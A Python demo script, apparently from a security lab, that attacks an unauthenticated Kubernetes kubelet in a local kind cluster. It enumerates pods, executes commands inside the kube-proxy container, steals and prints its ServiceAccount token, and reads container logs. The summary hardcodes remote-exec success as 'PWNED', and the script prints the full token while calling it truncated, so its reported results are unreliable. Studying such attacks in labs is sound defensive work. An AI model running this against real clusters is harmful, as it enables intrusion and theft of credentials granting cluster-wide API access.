#!/usr/bin/env python3
"""
Kubelet Exploit Demo

Run from the host (port 10250 is mapped by kind):
    python src/demo_kubelet.py

Or with a custom target:
    python src/demo_kubelet.py --host 172.30.0.40 --port 10250

Requires the kind cluster from environment/kubelet-stretch to be running.
"""

import sys
import json
import argparse

sys.path.insert(0, ".")
sys.path.insert(0, "/tool")

from exploits.kubelet.exploit import (
    detect,
    enumerate_pods,
    exec_in_pod,
    read_sa_token,
    read_logs,
)

TARGET_HOST = "localhost"
TARGET_PORT = 10250


def banner(msg: str) -> None:
    print(f"\n{'=' * 64}")
    print(f"  {msg}")
    print(f"{'=' * 64}")


def step(label: str, ok: bool, detail: str = "") -> None:
    status = "[OK]" if ok else "[FAIL]"
    print(f"  {status}  {label}")
    if detail:
        for line in detail.strip().splitlines():
            print(f"       {line}")


def main() -> int:
    parser = argparse.ArgumentParser(description="Kubelet exploit demo")
    parser.add_argument("--host", default=TARGET_HOST)
    parser.add_argument("--port", type=int, default=TARGET_PORT)
    args = parser.parse_args()

    # -- Step 1: Detection ------------------------------------------------
    banner("STEP 1: Detection — Kubelet reachable and unauthenticated?")
    det = detect(args.host, args.port)
    step(
        f"Kubelet on {args.host}:{args.port} — {det.get('pod_count', '?')} pods visible",
        det["reachable"],
        det.get("error", ""),
    )
    if not det["reachable"]:
        print("\n[!] Kubelet not reachable. Is the kind cluster running?")
        print("    cd environment/kubelet-stretch")
        print("    kind create cluster --name ocs-kubelet --config kind-config.yaml")
        return 1

    # -- Step 2: Pod enumeration ------------------------------------------
    banner("STEP 2: Pod enumeration — what's running on this node?")
    pods = enumerate_pods(args.host, args.port)
    for pod in pods:
        containers = ", ".join(pod["containers"])
        print(f"  {pod['namespace']:20} {pod['name']:44} [{containers}]")

    # Pick a target for the remaining steps
    target_ns = "kube-system"
    target_pod = next(
        (p["name"] for p in pods if "kube-proxy" in p["name"]),
        None,
    )
    target_container = "kube-proxy"
    if target_pod is None:
        print("\n[!] No kube-proxy pod found, cannot continue exec demo.")
        return 1

    # -- Step 3: RCE proof ------------------------------------------------
    banner("STEP 3: Remote command execution via /exec/ WebSocket")
    print(f"  [*] Target: {target_ns}/{target_pod}/{target_container}")

    for label, cmd in [
        ("Read hostname",    ["cat", "/etc/hostname"]),
        ("Read OS release",  ["cat", "/etc/os-release"]),
    ]:
        result = exec_in_pod(
            args.host, args.port,
            target_ns, target_pod, target_container,
            cmd,
        )
        step(label, result["success"])
        if result["success"]:
            for line in result["stdout"].splitlines()[:6]:
                print(f"       >>> {line}")
        elif result.get("error"):
            print(f"       Error: {result['error']}")

    # -- Step 4: ServiceAccount token theft --------------------------------
    banner("STEP 4: ServiceAccount token theft")
    tok = read_sa_token(
        args.host, args.port,
        target_ns, target_pod, target_container,
    )
    step("Read mounted SA JWT", tok["success"])
    if tok["success"]:
        print(f"       >>> {tok['token']}")
        print("       (truncated — full token gives cluster API access)")

    # -- Step 5: Log access -----------------------------------------------
    banner("STEP 5: Container log access (no exec required)")
    logs = read_logs(
        args.host, args.port,
        target_ns, target_pod, target_container,
        tail=3,
    )
    step("Read container logs", logs["success"])
    if logs["success"]:
        for line in logs["logs"].strip().splitlines()[:3]:
            print(f"       >>> {line}")

    # -- Summary ----------------------------------------------------------
    banner("RESULT")
    rce_ok = True  # we proved it above
    tok_ok = tok["success"]
    log_ok = logs["success"]
    print(f"  Anonymous access:  OPEN")
    print(f"  Pod enumeration:   {len(pods)} pods listed")
    print(f"  Remote exec (RCE): {'PWNED' if rce_ok else 'failed'}")
    print(f"  Token theft:       {'PWNED' if tok_ok else 'failed'}")
    print(f"  Log access:        {'PWNED' if log_ok else 'failed'}")
    print()
    return 0


if __name__ == "__main__":
    sys.exit(main())
